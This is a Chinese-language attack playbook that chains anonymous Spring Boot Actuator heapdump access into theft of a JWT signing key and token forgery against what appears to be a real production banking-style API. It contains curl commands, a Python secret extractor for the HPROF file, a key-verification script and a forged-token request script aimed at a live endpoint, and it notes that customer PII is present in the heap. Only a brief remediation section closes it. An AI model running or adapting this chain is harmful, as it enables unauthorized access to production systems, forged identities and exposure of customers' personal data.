# Spring Boot Actuator heapdump 未授权 → JWT 签名密钥恢复 → 生产端伪造令牌

## 0. 判型与前置

- 目标形态：Spring Boot 3 + Actuator v3，context-path 形如 `vcmd-*-orquestrador-*`，部署在 Akamai/CDN 边缘之后。
- 判据特征：`/…/actuator` 的 media type 为 `application/vnd.spring-boot.actuator.v3+json`。
- **前缀语义（最容易踩的坑）**：前端 bundle 里常见 `host = "service"` + `"api/v1/..."` 拼接。边缘按字面把 `/service` 前缀剥掉后转发到后端 origin，即：
  - 边缘 `/serviceactuator` → 后端 `/actuator`
  - 边缘 `/servicev3/api-docs` → 后端 `/v3/api-docs`
  - 边缘 `/serviceapi/v1/...` → 后端 `/api/v1/...`
  漏了 `/service` 只会落到 SPA 兜底或 404。
- 零 Cookie / 零 Authorization。
- 执行机若挂系统代理/fake-ip，所有 curl 必须 `--noproxy '*'`（Python 用 `requests.Session().trust_env=False`），否则代理页会造出假 200。
- heapdump 单次 80MB+，只拉一次，别循环。

## 1. 一击定性：Actuator 索引匿名可读

```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0' -D- -o act_root.json \
  https://<HOST>/serviceactuator
```

判据（三条同时成立才算命中）：
1. HTTP/2 200；
2. `content-type: application/vnd.spring-boot.actuator.v3+json`；
3. body 的 `_links` 中出现 `heapdump` / `env` / `configprops` / `beans` / `loggers` / `threaddump` / `mappings` / `metrics` / `scheduledtasks` / `sbom`。

## 2. 拉取 heapdump

```bash
curl -sk --noproxy '*' -o heap.hprof \
  -w 'status=%{http_code} size=%{size_download}\n' \
  https://<HOST>/serviceactuator/heapdump

head -c 18 heap.hprof; echo
# 期望：JAVA PROFILE 1.0.2
```

注意：
- 响应头 `content-length` 与实测 `size_download` 可能不一致（分块/压缩/重定向），**以文件头 `JAVA PROFILE 1.0.2` 为准**。
- 下载被截断时堆解析会缺段，务必先校验文件头与体积再往下走。
- 该接口通常不带缓存，重复拉只会增加流量与暴露风险。

## 3. 离线提取明文密钥

HPROF 里同一字符串可能以 UTF-8（实际是改良 UTF-8/latin-1 视图）与 UTF-16-LE 两种形态存在，**两种都要扫**，只扫 UTF-8 会漏。

```python
#!/usr/bin/env python3
# heap_secrets.py  —— 从 HPROF 中扫环境变量名 -> uuid 形值，以及 JWT 串
import re, sys

blob = open(sys.argv[1], 'rb').read()
views = [blob.decode('latin-1'), blob.decode('utf-16-le', 'ignore')]

KEY = re.compile(r'([A-Z][A-Z0-9_]{2,}(?:SECRET|API_KEY|TOKEN|PASSWORD|PASSWD|KEY)[A-Z0-9_]*)')
UUID = re.compile(r'[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}')
JWT = re.compile(r'eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}')

seen = set()
for v in views:
    for m in JWT.finditer(v):
        if m.group(0) not in seen:
            seen.add(m.group(0)); print('JWT  ', m.group(0)[:120] + '...')
    for m in KEY.finditer(v):
        name = m.group(1)
        window = v[m.end():m.end() + 200]
        vm = UUID.search(window)
        if vm and (name, vm.group(0)) not in seen:
            seen.add((name, vm.group(0)))
            print('ENV  ', name, '=', vm.group(0))
```

产出形如：
```
JWT  eyJ...（堆内捕获的真实生产 assertionToken / client assertion）
ENV  JWT_IDBRA_CLIENT_SECRET = <REDACTED>
ENV  JWT_CLIENT_SECRET      = <REDACTED>
ENV  <业务>_API_KEY         = <REDACTED>
ENV  JWT_GRANT_TYPE         = urn:ietf:params:oauth:grant-type:jwt-bearer
```

说明：
- 同一服务里 **assertionToken 的签名密钥与 client assertion 的签名密钥通常是两把**，别混用。
- 堆里还会看到客户 PII（姓名/住址/收入/邮箱）与 `credentials.sessionToken`（RS256，通常已过期）。这些只作证据，不要外带。

## 4. 离线验密钥（证明"是真密钥"，不是猜的）

```python
import hmac, hashlib, base64

def b64d(s):
    return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

def verify(token, secret):
    h, p, s = token.split('.')
    exp = base64.urlsafe_b64encode(
        hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest()
    ).rstrip(b'=').decode()
    return hmac.compare_digest(exp, s)

# 对每个候选 secret × 每个堆内捕获 token 跑一遍
# True 即该 token 就是这把密钥签的
```

判据：用恢复的密钥能对堆里捕获的**全部**同类型真实 token 复算出相同签名（`compare_digest` 全 True），则密钥为真。若一个都不匹配，说明拿到的是旧实例/其他服务的密钥，或用了另一把（client vs assertion）。

## 5. 线上分叉验证（证明生产端接受伪造）

把恢复的密钥签出的 assertionToken，按堆内真实请求模板发出（claims 结构照抄，只替换主体标识与 `iat`/`exp`）：

```python
#!/usr/bin/env python3
import json, hmac, hashlib, base64, time, ssl, urllib.request

HOST     = 'https://<HOST>'
SECRET   = '<REDACTED>'   # 从 heap 恢复，对应 assertionToken
ENDPOINT = '/serviceapi/v1/multicanal/idbra/dados-complementares'

def b64e(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def sign(payload, secret, header=None):
    header = header or {"alg": "HS256", "typ": "JWT"}
    h = b64e(json.dumps(header, separators=(',', ':')).encode())
    p = b64e(json.dumps(payload, separators=(',', ':')).encode())
    s = b64e(hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest())
    return f'{h}.{p}.{s}'

now = int(time.time())
payload = {                      # ← 按堆内真实 token 的 claims 结构照抄
    "<sub/claim>": "<CPF/TARGET>",
    "iat": now,
    "exp": now + 600,
}
token = sign(payload, SECRET)

body = json.dumps({ "<按 OpenAPI / 堆内真实请求模板填>": "<...>" }).encode()
req = urllib.request.Request(
    HOST + ENDPOINT, data=body, method='POST',
    headers={'Content-Type': 'application/json',
             'Authorization': 'Bearer ' + token,
             '<其它必需头，照抄堆内模板>': '<...>'})
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
try:
    r = urllib.request.urlopen(req, context=ctx, timeout=30)
    print(r.status, len(r.read()))
except urllib.error.HTTPError as e:
    print(e.code, e.read()[:500])
```

判据分叉：
- **错误/未用密钥** → `HTTP 422`，body 形如
  `{"data":{"erros":[{"codigo":"422","mensagem":"AssertionToken não validado verifique a secret key de assinatura do JWT"}]}}`（约 123B）
- **恢复密钥正确签名** → 签名层通过：
  - `HTTP 204` / 0B = 该主体无凭据共享授权 / 无已注册事务号（**NoContent，不是失败**，证明的正是"生产端接受了你伪的 token"）；
  - `HTTP 200` + 业务 JSON = 命中已授权主体/事务号，拿到真实业务数据。
- 用同一个主体做错/对两次请求的 422 vs 204 分叉，是最干净的"接受"证据。

## 6. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 404 或 SPA 首页 | 漏了边缘前缀 `/service`；按 bundle 里的 host 变量还原 |
| 200 但内容是代理页 | 本机代理劫持；`--noproxy '*'` / `trust_env=False` |
| heapdump 解析缺字符串 | 下载被截断；校验 `JAVA PROFILE 1.0.2` 与体积 |
| 扫不到密钥 | 只按 UTF-8 解码；HPROF 里 UTF-16-LE 也要扫 |
| 密钥复算签名不匹配 | 拿错密钥（client vs assertion）或旧实例密钥 |
| 伪造后仍 422 | 密钥错 / claims 结构自造 / 时间窗越界 |
| 伪造后 204 就以为没打通 | 204 是签名通过；业务 200 取决于主体授权态 |

## 7. 同 BFF 的附赠面（一次拿全）

- `GET /serviceactuator/mappings` → 全量路由表 + Controller 类名/方法名（匿名）。
- `GET /servicev3/api-docs` → 全量 OpenAPI + 40+ DTO schema（匿名），后续请求体字段不用猜。
- 写端点鉴权只做头存在性检查：
  - 不带 `Authorization` → `400 Required header 'Authorization' is not present.`
  - 任意非空值（如 `Bearer abc`）→ 直接进入 Controller 业务字段校验（`422 …Campo obrigatório`），**无 token 签名校验**。
  这一层单独可用（不需要密钥）就能做接口测绘与参数探测。

## 8. 结论口径

- 高危点不在"能读到堆"，而在"堆里有明文 HMAC 签名密钥，且生产端真的用它验签"。
- 拿到密钥 = 具备该 BFF 的**任意主体令牌签发能力**；能否读到业务数据只取决于目标主体是否处于已授权/已注册状态。
- 处置建议：Actuator 全端点（尤其 heapdump/env/configprops）在边缘做 deny；密钥移出环境变量明文、轮换；业务端点改真实 JWT 签名校验。